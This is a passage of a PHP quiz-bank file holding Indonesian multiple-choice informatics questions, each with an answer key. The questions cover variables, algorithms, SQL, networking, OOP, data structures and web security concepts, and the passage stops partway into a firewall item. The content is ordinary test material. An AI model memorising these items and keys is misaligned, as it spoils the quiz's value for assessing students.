<?php

/**
 * Bank soal Kuis Informatika Tingkat Mahasiswa (75 soal).
 * Struktur: 3 tingkat kesulitan (Mudah, Sedang, Sulit) x 5 level x 5 soal.
 */
return [
    'Mudah' => [
        'Level 1' => [
            // 1. Variabel dan tipe data
            [
                'pertanyaan' => 'Dalam bahasa pemrograman bertipe statis seperti Java atau C++, seorang mahasiswa menyimpan nilai IPK 3.85 ke dalam variabel bertipe integer (`int`). Apa dampak yang terjadi saat kompilasi atau eksekusi?',
                'pilihan' => [
                    'a' => 'Program otomatis mengubah tipe variabel menjadi string agar tidak kehilangan angka',
                    'b' => 'Nilai desimal akan ditolak oleh compiler atau terpotong bagian pecahannya menjadi 3',
                    'c' => 'Variabel akan menyimpan angka 3.85 dengan pembulatan ke atas menjadi 4',
                    'd' => 'Sistem operasi akan mengalokasikan memori dua kali lipat untuk menampung koma',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 2. Operator aritmatika dan logika
            [
                'pertanyaan' => 'Perhatikan ekspresi logika berikut pada pemrograman: `(10 % 3 == 1) && !(5 > 8 || 2 == 2)`. Nilai boolean yang dihasilkan dari evaluasi ekspresi tersebut adalah ...',
                'pilihan' => [
                    'a' => 'true, karena kedua sisi operator && bernilai benar',
                    'b' => 'true, karena operator ! hanya membalikkan nilai 5 > 8',
                    'c' => 'false, karena hasil negasi di sisi kanan bernilai salah',
                    'd' => 'false, karena 10 % 3 menghasilkan nilai 3 bukan 1',
                ],
                'kunci_jawaban' => 'c',
            ],
            // 3. Percabangan
            [
                'pertanyaan' => 'Sebuah sistem akademik menentukan predikat kelulusan dengan `if (nilai >= 85) { "A"; } else if (nilai >= 75) { "B"; } else { "C"; }`. Jika seorang mahasiswa memperoleh nilai 85, mengapa output yang dihasilkan hanya "A" dan bukan "A" dan "B" sekaligus?',
                'pilihan' => [
                    'a' => 'Karena blok `else if` hanya dieksekusi apabila seluruh kondisi di atasnya bernilai salah',
                    'b' => 'Karena variabel `nilai` otomatis dihapus setelah kondisi pertama terpenuhi',
                    'c' => 'Karena operator `>=` hanya dapat digunakan satu kali dalam satu fungsi',
                    'd' => 'Karena blok `else if` memiliki prioritas eksekusi lebih rendah daripada `else`',
                ],
                'kunci_jawaban' => 'a',
            ],
            // 4. Perulangan
            [
                'pertanyaan' => 'Perhatikan potongan kode berikut: `int total = 0; for (int i = 1; i <= 5; i += 2) { total += i; }`. Berapakah nilai akhir variabel `total` setelah perulangan selesai dijalankan?',
                'pilihan' => [
                    'a' => '6',
                    'b' => '8',
                    'c' => '15',
                    'd' => '9',
                ],
                'kunci_jawaban' => 'd',
            ],
            // 5. Fungsi atau prosedur
            [
                'pertanyaan' => 'Seorang programmer memisahkan logika perhitungan pajak ke dalam sebuah fungsi `hitungPajak(double gaji)` yang mengembalikan nilai `double`. Keuntungan utama pendekatan modular ini dibandingkan menulis ulang rumus di banyak tempat adalah ...',
                'pilihan' => [
                    'a' => 'Menghilangkan kebutuhan penggunaan tipe data pada parameter input',
                    'b' => 'Membuat program dapat berjalan tanpa melalui proses kompilasi',
                    'c' => 'Memudahkan pemeliharaan kode karena perubahan aturan pajak cukup dilakukan di satu fungsi',
                    'd' => 'Menjamin kecepatan eksekusi program meningkat hingga sepuluh kali lipat',
                ],
                'kunci_jawaban' => 'c',
            ],
        ],
        'Level 2' => [
            // 1. Pengertian algoritma
            [
                'pertanyaan' => 'Sebuah prosedur pencarian rute terpendek memiliki langkah yang jelas dan terurut, tetapi pada kondisi tertentu terus berputar pada dua simpul tanpa pernah berhenti. Ciri penting algoritma yang dilanggar oleh prosedur tersebut adalah ...',
                'pilihan' => [
                    'a' => 'Finiteness, karena algoritma harus berhenti setelah sejumlah langkah terbatas',
                    'b' => 'Input, karena algoritma wajib menerima minimal dua parameter masukan',
                    'c' => 'Generality, karena algoritma hanya boleh berlaku untuk satu kasus spesifik',
                    'd' => 'Ambiguity, karena setiap instruksi harus memiliki lebih dari satu penafsiran',
                ],
                'kunci_jawaban' => 'a',
            ],
            // 2. Pseudocode
            [
                'pertanyaan' => 'Dalam perancangan perangkat lunak, tim pengembang menulis logika validasi transaksi menggunakan pseudocode sebelum mengimplementasikannya ke Python atau Go. Tujuan utama penggunaan pseudocode pada tahap ini adalah ...',
                'pilihan' => [
                    'a' => 'Menguji performa penggunaan memori secara langsung pada prosesor',
                    'b' => 'Menyajikan alur logika secara terstruktur tanpa terikat sintaks bahasa tertentu',
                    'c' => 'Mengubah kode sumber menjadi file biner yang siap dieksekusi sistem operasi',
                    'd' => 'Menggantikan fungsi basis data dalam menyimpan data transaksi sementara',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 3. Flowchart
            [
                'pertanyaan' => 'Pada diagram alir (flowchart) sistem login mahasiswa, terdapat langkah untuk memeriksa apakah kombinasi NIM dan kata sandi valid sebelum mengarahkan ke halaman beranda atau menampilkan pesan kesalahan. Simbol flowchart yang tepat untuk langkah pemeriksaan tersebut adalah ...',
                'pilihan' => [
                    'a' => 'Persegi panjang (Process)',
                    'b' => 'Jajar genjang (Input/Output)',
                    'c' => 'Belah ketupat (Decision)',
                    'd' => 'Oval (Terminator)',
                ],
                'kunci_jawaban' => 'c',
            ],
            // 4. Struktur algoritma
            [
                'pertanyaan' => 'Sebuah program membaca daftar nilai mahasiswa, menghitung rata-rata seluruh nilai jika jumlah mahasiswa lebih dari nol, lalu mencetak status kelulusan untuk masing-masing mahasiswa. Urutan struktur dasar algoritma yang digunakan secara berurutan adalah ...',
                'pilihan' => [
                    'a' => 'Runtunan, pemilihan, dan pengulangan',
                    'b' => 'Pengulangan, runtunan, dan rekursi',
                    'c' => 'Pemilihan, pengulangan, dan paralelisme',
                    'd' => 'Runtunan, enkapsulasi, dan pewarisan',
                ],
                'kunci_jawaban' => 'a',
            ],
            // 5. Analisis alur program sederhana
            [
                'pertanyaan' => 'Diketahui alur algoritma: (1) Tetapkan `x = 4` dan `y = 10`; (2) Jika `x * 2 < y`, maka `y = y - x`; (3) Jika tidak, `x = x + 3`; (4) Cetak `x + y`. Output yang dihasilkan oleh algoritma tersebut adalah ...',
                'pilihan' => [
                    'a' => '17',
                    'b' => '10',
                    'c' => '14',
                    'd' => '13',
                ],
                'kunci_jawaban' => 'b',
            ],
        ],
        'Level 3' => [
            // 1. Database dan DBMS
            [
                'pertanyaan' => 'Sebuah aplikasi kampus menyimpan data mahasiswa di file spreadsheet terpisah sehingga sering terjadi duplikasi dan konflik saat diakses dua admin bersamaan. Mengapa migrasi ke DBMS relasional seperti PostgreSQL menjadi solusi yang tepat?',
                'pilihan' => [
                    'a' => 'DBMS otomatis menghapus data lama setiap kali ada pengguna baru yang masuk',
                    'b' => 'DBMS mengelola integritas data, kontrol konkurensi, dan akses terstruktur secara terpusat',
                    'c' => 'DBMS tidak memerlukan skema tabel maupun aturan tipe data pada kolom',
                    'd' => 'DBMS menyimpan seluruh data hanya di dalam memori RAM agar tidak memakai disk',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 2. Primary Key
            [
                'pertanyaan' => 'Pada tabel `mahasiswa`, terdapat kolom `id`, `nim`, `nama`, dan `email`. Alasan `nim` atau `id` lebih tepat dijadikan Primary Key dibandingkan kolom `nama` adalah ...',
                'pilihan' => [
                    'a' => 'Kolom `nama` tidak dapat disimpan menggunakan tipe data teks di SQL',
                    'b' => 'Primary Key harus selalu berupa angka acak yang berubah setiap hari',
                    'c' => 'Kolom `nama` dapat bernilai sama pada dua orang berbeda, sedangkan Primary Key wajib unik dan tidak boleh NULL',
                    'd' => 'Primary Key hanya berfungsi untuk mempercantik tampilan tabel pada antarmuka admin',
                ],
                'kunci_jawaban' => 'c',
            ],
            // 3. Foreign Key
            [
                'pertanyaan' => 'Tabel `krs` memiliki kolom `mahasiswa_id` yang ditetapkan sebagai Foreign Key yang merujuk ke `mahasiswa(id)`. Apabila seorang admin mencoba memasukkan data KRS dengan `mahasiswa_id = 999` padahal ID tersebut belum ada di tabel `mahasiswa`, apa yang dilakukan DBMS?',
                'pilihan' => [
                    'a' => 'Menolak operasi insert untuk menjaga integritas referensial antar tabel',
                    'b' => 'Membuat baris baru secara otomatis di tabel `mahasiswa` dengan nama kosong',
                    'c' => 'Mengubah nilai `mahasiswa_id` menjadi 1 agar tetap dapat disimpan',
                    'd' => 'Menghapus constraint Foreign Key sementara selama transaksi berlangsung',
                ],
                'kunci_jawaban' => 'a',
            ],
            // 4. SQL dasar
            [
                'pertanyaan' => 'Seorang asisten lab ingin menampilkan kolom `nama` dan `ipk` dari tabel `mahasiswa` khusus untuk angkatan 2024 yang memiliki IPK di atas 3.50, diurutkan dari IPK tertinggi. Kueri SQL yang paling tepat adalah ...',
                'pilihan' => [
                    'a' => 'SELECT nama, ipk FROM mahasiswa WHERE angkatan = 2024 AND ipk > 3.50 ORDER BY ipk ASC;',
                    'b' => 'SELECT nama, ipk FROM mahasiswa WHERE angkatan = 2024 OR ipk > 3.50 ORDER BY ipk DESC;',
                    'c' => 'SELECT nama, ipk FROM mahasiswa GROUP BY angkatan = 2024 HAVING ipk > 3.50;',
                    'd' => 'SELECT nama, ipk FROM mahasiswa WHERE angkatan = 2024 AND ipk > 3.50 ORDER BY ipk DESC;',
                ],
                'kunci_jawaban' => 'd',
            ],
            // 5. Operasi CRUD
            [
                'pertanyaan' => 'Dalam sistem informasi perpustakaan berbasis SQL, seorang pustakawan memperbarui status peminjaman buku dari "Dipinjam" menjadi "Dikembalikan" berdasarkan `id_peminjaman`. Operasi CRUD dan perintah SQL yang sesuai adalah ...',
                'pilihan' => [
                    'a' => 'Create menggunakan perintah `INSERT INTO`',
                    'b' => 'Read menggunakan perintah `SELECT ... WHERE`',
                    'c' => 'Update menggunakan perintah `UPDATE ... SET ... WHERE`',
                    'd' => 'Delete menggunakan perintah `ALTER TABLE ... MODIFY`',
                ],
                'kunci_jawaban' => 'c',
            ],
        ],
        'Level 4' => [
            // 1. Pengertian jaringan komputer
            [
                'pertanyaan' => 'Sebuah laboratorium komputer menghubungkan 30 PC ke satu server lokal agar mahasiswa dapat berbagi printer dan mengakses repositori modul praktikum secara bersamaan. Manfaat utama jaringan komputer pada skenario tersebut adalah ...',
                'pilihan' => [
                    'a' => 'Resource sharing dan pertukaran data terpusat antar perangkat',
                    'b' => 'Menghilangkan kebutuhan sistem operasi pada setiap PC klien',
                    'c' => 'Meningkatkan kapasitas penyimpanan fisik hardisk di masing-masing PC',
                    'd' => 'Menjamin seluruh komputer kebal terhadap kerusakan perangkat keras',
                ],
                'kunci_jawaban' => 'a',
            ],
            // 2. IP Address
            [
                'pertanyaan' => 'Dua komputer berada pada jaringan lokal dengan subnet mask `255.255.255.0`. Komputer A memiliki IP `192.168.10.15` dan Komputer B memiliki IP `192.168.10.42`. Pernyataan yang tepat mengenai kedua alamat IP tersebut adalah ...',
                'pilihan' => [
                    'a' => 'Keduanya berada pada network ID yang berbeda sehingga wajib melalui router internet',
                    'b' => 'Keduanya berada pada network ID yang sama yaitu `192.168.10.0` dengan host ID berbeda',
                    'c' => 'Alamat `192.168.10.15` merupakan alamat publik yang langsung dapat diakses dari luar negeri',
                    'd' => 'Subnet mask `255.255.255.0` menandakan hanya 2 host yang dapat terhubung di jaringan',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 3. LAN, MAN, WAN
            [
                'pertanyaan' => 'Sebuah universitas menghubungkan gedung rektorat di pusat kota dengan tiga fakultas cabang yang tersebar di beberapa kota berbeda menggunakan jalur komunikasi publik dan sewa bandwidth operator. Klasifikasi jaringan yang paling sesuai adalah ...',
                'pilihan' => [
                    'a' => 'PAN (Personal Area Network)',
                    'b' => 'LAN (Local Area Network)',
                    'c' => 'WAN (Wide Area Network)',
                    'd' => 'SAN (Storage Area Network)',
                ],
                'kunci_jawaban' => 'c',
            ],
            // 4. Fungsi router dan switch
            [
                'pertanyaan' => 'Perbedaan fungsi paling mendasar antara switch dan router dalam arsitektur jaringan kampus adalah ...',
                'pilihan' => [
                    'a' => 'Switch meneruskan frame berdasarkan MAC address dalam satu jaringan lokal, sedangkan router merutekan paket antar jaringan berbeda berdasarkan IP address',
                    'b' => 'Switch hanya bekerja pada jaringan nirkabel, sedangkan router hanya mendukung kabel UTP',
                    'c' => 'Router bekerja di lapisan fisik tanpa membaca alamat, sedangkan switch membaca URL website',
                    'd' => 'Switch berfungsi sebagai penyedia domain name, sedangkan router berfungsi sebagai web server',
                ],
                'kunci_jawaban' => 'a',
            ],
            // 5. Model OSI dasar
            [
                'pertanyaan' => 'Ketika mahasiswa membuka situs portal akademik menggunakan browser melalui protokol HTTPS, proses pembentukan permintaan HTTP hingga enkripsi sesi terjadi pada lapisan atas model OSI. Lapisan yang bertanggung jawab langsung menyediakan layanan antarmuka jaringan ke aplikasi pengguna adalah ...',
                'pilihan' => [
                    'a' => 'Physical Layer',
                    'b' => 'Data Link Layer',
                    'c' => 'Network Layer',
                    'd' => 'Application Layer',
                ],
                'kunci_jawaban' => 'd',
            ],
        ],
        'Level 5' => [
            // 1. Hardware dan software
            [
                'pertanyaan' => 'Saat menjalankan aplikasi compiler C++ untuk membangun program, komponen yang bertugas menerjemahkan instruksi pengguna dan mengoordinasikan perangkat keras fisik seperti SSD serta prosesor adalah ...',
                'pilihan' => [
                    'a' => 'Software aplikasi dan sistem, karena perangkat keras tidak dapat beroperasi tanpa instruksi perangkat lunak',
                    'b' => 'Power supply unit, karena menyuplai daya listrik ke seluruh komponen motherboard',
                    'c' => 'Perangkat input saja, karena hanya keyboard yang memberikan perintah biner ke CPU',
                    'd' => 'Casing dan heatsink, karena mengatur suhu prosesor saat kompilasi berlangsung',
                ],
                'kunci_jawaban' => 'a',
            ],
            // 2. Sistem operasi
            [
                'pertanyaan' => 'Seorang mahasiswa membuka IDE, browser, dan pemutar musik secara bersamaan pada laptop dengan satu prosesor multi-core. Peran sistem operasi yang memungkinkan ketiga aplikasi berjalan seolah bersamaan tanpa saling menimpa memori adalah ...',
                'pilihan' => [
                    'a' => 'Kompilasi statis dan defragmentasi disk',
                    'b' => 'Manajemen proses (scheduling) dan manajemen memori',
                    'c' => 'Rendering grafis 3D secara langsung oleh BIOS',
                    'd' => 'Pengubahan sinyal analog monitor menjadi sinyal digital',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 3. CPU dan RAM
            [
                'pertanyaan' => 'Mengapa data aplikasi yang sedang aktif berjalan dimuat terlebih dahulu dari SSD ke RAM sebelum diproses oleh CPU?',
                'pilihan' => [
                    'a' => 'Karena RAM bersifat non-volatile sehingga data tetap tersimpan saat listrik padam',
                    'b' => 'Karena kapasitas RAM selalu lebih besar daripada kapasitas SSD pada komputer modern',
                    'c' => 'Karena kecepatan akses RAM jauh lebih tinggi dibandingkan penyimpanan sekunder sehingga CPU tidak mengalami bottleneck berat',
                    'd' => 'Karena CPU hanya mampu membaca file berformat teks dari RAM dan tidak dari SSD',
                ],
                'kunci_jawaban' => 'c',
            ],
            // 4. Sistem bilangan biner
            [
                'pertanyaan' => 'Dalam arsitektur komputer, sebuah register 8-bit menyimpan nilai biner `00101101`. Nilai desimal yang direpresentasikan oleh bilangan biner tak bertanda (unsigned) tersebut adalah ...',
                'pilihan' => [
                    'a' => '43',
                    'b' => '45',
                    'c' => '53',
                    'd' => '37',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 5. Representasi data digital
            [
                'pertanyaan' => 'Sebuah sistem menggunakan pengkodean ASCII standar 7-bit (disimpan dalam 1 byte per karakter) untuk menyimpan string `"IF2026"` tanpa karakter null-terminator. Berapakah total bit yang dibutuhkan untuk merepresentasikan string tersebut?',
                'pilihan' => [
                    'a' => '24 bit',
                    'b' => '36 bit',
                    'c' => '48 bit',
                    'd' => '64 bit',
                ],
                'kunci_jawaban' => 'c',
            ],
        ],
    ],

    'Sedang' => [
        'Level 1' => [
            // 1. Class dan Object
            [
                'pertanyaan' => 'Dalam pemrograman berorientasi objek, kelas `Mahasiswa` memiliki atribut `nim` dan `nama`, serta metode `daftarMataKuliah()`. Jika program membuat tiga instance berbeda (`mhs1`, `mhs2`, `mhs3`) dari kelas tersebut, pernyataan yang benar adalah ...',
                'pilihan' => [
                    'a' => 'Ketiga objek berbagi nilai `nim` yang sama secara otomatis pada memori',
                    'b' => 'Kelas bertindak sebagai blueprint, sedangkan setiap objek memiliki state atributnya masing-masing di memori',
                    'c' => 'Metode `daftarMataKuliah()` harus ditulis ulang di setiap objek agar dapat dipanggil',
                    'd' => 'Objek dapat dibuat terlebih dahulu tanpa perlu mendefinisikan struktur kelasnya',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 2. Encapsulation
            [
                'pertanyaan' => 'Pada kelas `RekeningBank`, atribut `saldo` dideklarasikan sebagai `private` dan hanya dapat diubah melalui metode `setor(double jumlah)` yang memvalidasi agar `jumlah > 0`. Prinsip OOP yang diterapkan oleh desain tersebut beserta tujuannya adalah ...',
                'pilihan' => [
                    'a' => 'Encapsulation, untuk melindungi integritas state internal objek dari modifikasi langsung yang tidak valid',
                    'b' => 'Inheritance, untuk mewariskan atribut `saldo` ke seluruh kelas lain dalam proyek',
                    'c' => 'Polymorphism, untuk mengubah tipe data `saldo` dari double menjadi integer saat runtime',
                    'd' => 'Coupling, untuk mempererat ketergantungan antar kelas agar kode lebih singkat',
                ],
                'kunci_jawaban' => 'a',
            ],
            // 3. Inheritance
            [
                'pertanyaan' => 'Kelas `Kendaraan` memiliki metode `nyalakanMesin()`. Kelas `Motor` mewarisi `Kendaraan` dan menambahkan atribut `kapasitasTangki`. Jika objek `Motor` memanggil `nyalakanMesin()`, apa yang terjadi?',
                'pilihan' => [
                    'a' => 'Terjadi error kompilasi karena `nyalakanMesin()` tidak ditulis ulang di kelas `Motor`',
                    'b' => 'Objek `Motor` dapat langsung menggunakan metode `nyalakanMesin()` yang diwarisi dari superclass `Kendaraan`',
                    'c' => 'Kelas `Kendaraan` otomatis memperoleh atribut `kapasitasTangki` dari kelas `Motor`',
                    'd' => 'Metode `nyalakanMesin()` hanya bisa dipanggil jika atribut `kapasitasTangki` bernilai nol',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 4. Polymorphism
            [
                'pertanyaan' => 'Kelas `Pembayaran` memiliki metode `proses(double total)`. Subclass `PembayaranQRIS` dan `PembayaranKartu` masing-masing melakukan override terhadap `proses()`. Ketika sebuah array bertipe `Pembayaran[]` berisi objek kedua subclass tersebut dan dipanggil `item.proses(50000)`, perilaku yang terjadi disebut ...',
                'pilihan' => [
                    'a' => 'Dynamic polymorphism (method overriding), karena implementasi yang dieksekusi ditentukan oleh tipe aktual objek saat runtime',
                    'b' => 'Constructor chaining, karena objek memanggil konstruktor kelas induk berulang kali',
                    'c' => 'Static binding, karena compiler memaksa semua objek menjalankan metode milik superclass',
                    'd' => 'Multiple inheritance, karena satu objek mewarisi dua antarmuka sekaligus',
                ],
                'kunci_jawaban' => 'a',
            ],
            // 5. Abstraction
            [
                'pertanyaan' => 'Seorang arsitek perangkat lunak mendefinisikan interface `NotifikasiService` dengan metode `kirim(String tujuan, String pesan)` tanpa menuliskan detail pengiriman email maupun SMS di dalamnya. Tujuan utama penerapan abstraction ini adalah ...',
                'pilihan' => [
                    'a' => 'Menghapus seluruh kelas implementasi agar ukuran file proyek lebih kecil',
                    'b' => 'Memisahkan kontrak perilaku yang harus dipenuhi dari detail implementasi teknisnya',
                    'c' => 'Memaksa seluruh metode di dalam sistem menjadi bertipe statis',
                    'd' => 'Mengizinkan variabel lokal diakses secara global tanpa parameter',
                ],
                'kunci_jawaban' => 'b',
            ],
        ],
        'Level 2' => [
            // 1. Array dan Linked List
            [
                'pertanyaan' => 'Sebuah fitur aplikasi membutuhkan akses elemen acak berdasarkan indeks sangat sering (`O(1)`), namun hampir tidak pernah menyisipkan data di tengah koleksi. Struktur data yang lebih tepat dipilih beserta alasannya adalah ...',
                'pilihan' => [
                    'a' => 'Singly Linked List, karena setiap node menyimpan pointer sehingga akses indeks lebih cepat',
                    'b' => 'Doubly Linked List, karena tidak membutuhkan alokasi memori yang bersebelahan',
                    'c' => 'Array, karena elemen disimpan secara kontigu di memori sehingga alamat indeks dapat dihitung langsung',
                    'd' => 'Stack, karena elemen paling tengah dapat diambil tanpa menelusuri elemen lain',
                ],
                'kunci_jawaban' => 'c',
            ],
            // 2. Stack dan Queue
            [
                'pertanyaan' => 'Sebuah antrean cetak dokumen menggunakan Queue, sedangkan fitur "Undo" pada editor teks menggunakan Stack. Jika dokumen A, B, C dimasukkan berurutan ke Queue dan aksi X, Y, Z dimasukkan berurutan ke Stack, urutan elemen pertama yang keluar dari Queue dan Stack masing-masing adalah ...',
                'pilihan' => [
                    'a' => 'Queue mengeluarkan C, Stack mengeluarkan X',
                    'b' => 'Queue mengeluarkan A, Stack mengeluarkan Z',
                    'c' => 'Queue mengeluarkan A, Stack mengeluarkan X',
                    'd' => 'Queue mengeluarkan B, Stack mengeluarkan Y',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 3. Searching
            [
                'pertanyaan' => 'Diketahui array terurut `[4, 9, 12, 17, 23, 31, 45, 58]`. Jika dilakukan pencarian nilai `23` menggunakan Binary Search (indeks tengah dibulatkan ke bawah), berapa kali perbandingan elemen tengah dilakukan hingga nilai `23` ditemukan?',
                'pilihan' => [
                    'a' => '1 kali',
                    'b' => '2 kali',
                    'c' => '3 kali',
                    'd' => '4 kali',
                ],
                'kunci_jawaban' => 'c',
            ],
            // 4. Sorting
            [
                'pertanyaan' => 'Perhatikan array `[5, 2, 4, 1, 3]` yang diurutkan menaik menggunakan Insertion Sort. Bagaimana kondisi array tepat setelah iterasi untuk elemen keempat (indeks ke-3, bernilai `1`) selesai diproses?',
                'pilihan' => [
                    'a' => '[1, 2, 4, 5, 3]',
                    'b' => '[2, 4, 5, 1, 3]',
                    'c' => '[1, 2, 3, 4, 5]',
                    'd' => '[1, 5, 2, 4, 3]',
                ],
                'kunci_jawaban' => 'a',
            ],
            // 5. Kompleksitas algoritma Big O dasar
            [
                'pertanyaan' => 'Sebuah fungsi mencari pasangan dua angka dalam array berukuran `n` menggunakan dua perulangan bersarang (`for i = 0..n-1` dan `for j = i+1..n-1`). Kompleksitas waktu asimtotik terburuk (Big O) dari fungsi tersebut adalah ...',
                'pilihan' => [
                    'a' => 'O(n)',
                    'b' => 'O(n log n)',
                    'c' => 'O(n²)',
                    'd' => 'O(2ⁿ)',
                ],
                'kunci_jawaban' => 'c',
            ],
        ],
        'Level 3' => [
            // 1. Relasi antar tabel
            [
                'pertanyaan' => 'Dalam sistem akademik, satu mahasiswa dapat mengambil banyak mata kuliah, dan satu mata kuliah dapat diambil oleh banyak mahasiswa. Cara pemodelan relasi yang tepat pada basis data relasional adalah ...',
                'pilihan' => [
                    'a' => 'Menambahkan banyak kolom `matkul_1`, `matkul_2`, `matkul_3` di tabel `mahasiswa`',
                    'b' => 'Membuat tabel perantara (junction table) seperti `krs` yang memiliki Foreign Key ke `mahasiswa` dan `mata_kuliah`',
                    'c' => 'Menggabungkan tabel `mahasiswa` dan `mata_kuliah` menjadi satu tabel tunggal tanpa Primary Key',
                    'd' => 'Menyimpan daftar ID mata kuliah dalam satu kolom string dipisahkan koma pada tabel `mahasiswa`',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 2. Normalisasi database
            [
                'pertanyaan' => 'Tabel `transaksi(id_transaksi, id_pelanggan, nama_pelanggan, alamat_pelanggan, total)` masih menyimpan `nama_pelanggan` dan `alamat_pelanggan` yang bergantung pada `id_pelanggan` (bukan langsung pada Primary Key `id_transaksi`). Ketergantungan transitif ini melanggar bentuk normal ...',
                'pilihan' => [
                    'a' => '1NF (First Normal Form)',
                    'b' => '2NF (Second Normal Form)',
                    'c' => '3NF (Third Normal Form)',
                    'd' => 'Denormalisasi penuh',
                ],
                'kunci_jawaban' => 'c',
            ],
            // 3. JOIN
            [
                'pertanyaan' => 'Seorang developer ingin menampilkan seluruh daftar mahasiswa beserta jumlah nilai kuisnya, termasuk mahasiswa yang belum pernah mengerjakan kuis sama sekali (agar tetap muncul dengan nilai NULL/0). Jenis JOIN yang paling tepat digunakan dari tabel `mahasiswa` ke `nilai` adalah ...',
                'pilihan' => [
                    'a' => 'INNER JOIN',
                    'b' => 'LEFT JOIN',
                    'c' => 'CROSS JOIN',
                    'd' => 'SELF JOIN',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 4. Subquery
            [
                'pertanyaan' => 'Kueri berikut dijalankan: `SELECT nama FROM mahasiswa WHERE ipk > (SELECT AVG(ipk) FROM mahasiswa);`. Fungsi utama subquery pada kueri tersebut adalah ...',
                'pilihan' => [
                    'a' => 'Menghitung nilai rata-rata IPK seluruh mahasiswa secara dinamis sebagai pembanding pada klausa WHERE',
                    'b' => 'Mengubah nilai IPK setiap mahasiswa menjadi nilai rata-rata kelas',
                    'c' => 'Mengurutkan hasil pencarian berdasarkan abjad nama mahasiswa secara menurun',
                    'd' => 'Menghapus baris mahasiswa yang memiliki IPK di bawah rata-rata',
                ],
                'kunci_jawaban' => 'a',
            ],
            // 5. Indexing dan transaksi database
            [
                'pertanyaan' => 'Pada sistem transfer saldo antar rekening, operasi pengurangan saldo pengirim berhasil, namun penambahan saldo penerima gagal karena gangguan server. Properti transaksi ACID yang memastikan seluruh operasi dibatalkan (rollback) agar saldo tidak hilang adalah ...',
                'pilihan' => [
                    'a' => 'Atomicity',
                    'b' => 'Durability',
                    'c' => 'Indexing',
                    'd' => 'Redundancy',
                ],
                'kunci_jawaban' => 'a',
            ],
        ],
        'Level 4' => [
            // 1. HTTP dan HTTPS
            [
                'pertanyaan' => 'Ketika pengguna mengirimkan data login melalui formulir web, mengapa protokol HTTPS jauh lebih aman dibandingkan HTTP standar?',
                'pilihan' => [
                    'a' => 'HTTPS menyembunyikan alamat IP server dari DNS publik',
                    'b' => 'HTTPS mengenkripsi saluran komunikasi menggunakan TLS/SSL sehingga payload tidak mudah disadap atau dimodifikasi di tengah jalan',
                    'c' => 'HTTPS menghapus seluruh cookie dari browser secara otomatis setelah setiap request',
                    'd' => 'HTTPS hanya mengizinkan metode GET sehingga password tidak pernah dikirim ke server',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 2. REST API
            [
                'pertanyaan' => 'Dalam perancangan RESTful API untuk manajemen data mahasiswa, seorang klien mengirimkan request `POST /api/mahasiswa` dengan payload JSON yang valid dan berhasil membuat resource baru di server. Kode status HTTP yang paling tepat dikembalikan server adalah ...',
                'pilihan' => [
                    'a' => '201 Created',
                    'b' => '204 No Content',
                    'c' => '301 Moved Permanently',
                    'd' => '404 Not Found',
                ],
                'kunci_jawaban' => 'a',
            ],
            // 3. MVC Architecture
            [
                'pertanyaan' => 'Dalam arsitektur Model-View-Controller (MVC) pada framework seperti Laravel, komponen yang bertanggung jawab menerima request HTTP, memvalidasi input, memanggil logika bisnis/model, dan menentukan respons yang dikembalikan adalah ...',
                'pilihan' => [
                    'a' => 'View',
                    'b' => 'Migration',
                    'c' => 'Controller',
                    'd' => 'Seeder',
                ],
                'kunci_jawaban' => 'c',
            ],
            // 4. Session dan Authentication
            [
                'pertanyaan' => 'Pada aplikasi SPA atau mobile yang mengakses REST API secara stateless menggunakan JSON Web Token (JWT), bagaimana server mengenali identitas pengguna pada setiap request yang masuk?',
                'pilihan' => [
                    'a' => 'Server menyimpan seluruh state UI pengguna di dalam session file pada disk server',
                    'b' => 'Klien mengirimkan token JWT pada header Authorization (Bearer), lalu server memverifikasi tanda tangan kriptografis token tersebut',
                    'c' => 'Klien mengirimkan password plain-text di parameter URL pada setiap request',
                    'd' => 'Server mengidentifikasi pengguna semata-mata dari resolusi layar perangkat klien',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 5. Frontend dan Backend
            [
                'pertanyaan' => 'Seorang developer hanya menerapkan validasi input harga dan hak akses admin di kode JavaScript frontend tanpa mengeceknya kembali di backend. Risiko utama dari keputusan arsitektur ini adalah ...',
                'pilihan' => [
                    'a' => 'Tampilan CSS di browser tidak dapat dirender dengan benar',
                    'b' => 'Pengguna jahat dapat memanipulasi request langsung ke endpoint API (misalnya via cURL/Postman) untuk melewati validasi frontend',
                    'c' => 'Database otomatis mengunci seluruh tabel karena tidak ada validasi HTML5',
                    'd' => 'Server backend akan kehabisan memori RAM saat mengirim file gambar statis',
                ],
                'kunci_jawaban' => 'b',
            ],
        ],
        'Level 5' => [
            // 1. TCP dan UDP
            [
                'pertanyaan' => 'Aplikasi video call real-time lebih memilih protokol UDP dibandingkan TCP untuk pengiriman stream audio/video, sedangkan transfer file penting menggunakan TCP. Alasan teknis utama di balik pilihan tersebut adalah ...',
                'pilihan' => [
                    'a' => 'UDP memiliki latensi lebih rendah karena tidak melakukan three-way handshake maupun pengiriman ulang paket yang hilang',
                    'b' => 'UDP selalu mengenkripsi paket secara bawaan sementara TCP mengirim data dalam bentuk teks biasa',
                    'c' => 'TCP tidak mendukung pengiriman data multimedia berukuran di atas 1 MB',
                    'd' => 'UDP menjamin seluruh paket tiba berurutan tanpa ada satu pun paket yang hilang',
                ],
                'kunci_jawaban' => 'a',
            ],
            // 2. DNS dan DHCP
            [
                'pertanyaan' => 'Saat laptop mahasiswa terhubung ke Wi-Fi kampus, ia langsung memperoleh alamat IP, subnet mask, dan default gateway secara otomatis, lalu dapat mengakses `siakad.kampus.ac.id` tanpa menghafal IP server. Dua layanan jaringan yang bekerja secara berurutan pada skenario ini adalah ...',
                'pilihan' => [
                    'a' => 'FTP dan SMTP',
                    'b' => 'SSH dan Telnet',
                    'c' => 'DHCP dan DNS',
                    'd' => 'ARP dan ICMP',
                ],
                'kunci_jawaban' => 'c',
            ],
            // 3. Firewall
            [
